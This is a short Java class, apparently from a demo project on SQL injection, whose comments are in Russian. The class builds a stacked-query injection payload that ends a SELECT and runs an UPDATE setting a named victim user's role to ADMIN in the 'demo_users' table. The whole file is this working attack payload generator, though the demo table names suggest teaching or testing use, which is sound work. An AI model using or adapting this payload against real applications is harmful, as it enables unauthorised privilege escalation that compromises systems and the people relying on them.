package io.tennis_scoreboard.demo.payload;

/**
 * Формирует "полезную нагрузку" для повышения привилегий конкретного пользователя
 * с использованием техники сложенного запроса (Stacked Query).
 */
public class PrivilegeEscalationPayload implements InjectionPayload {

    private final String victimUsername;

    public PrivilegeEscalationPayload(String victimUsername) {
        this.victimUsername = victimUsername;
    }

    @Override
    public String get() {
        // Завершаем SELECT-запрос и начинаем новый UPDATE для смены роли
        return String.format("' ; UPDATE demo_users SET demo_role = 'ADMIN' WHERE demo_username = '%s' -- ", victimUsername);
    }
}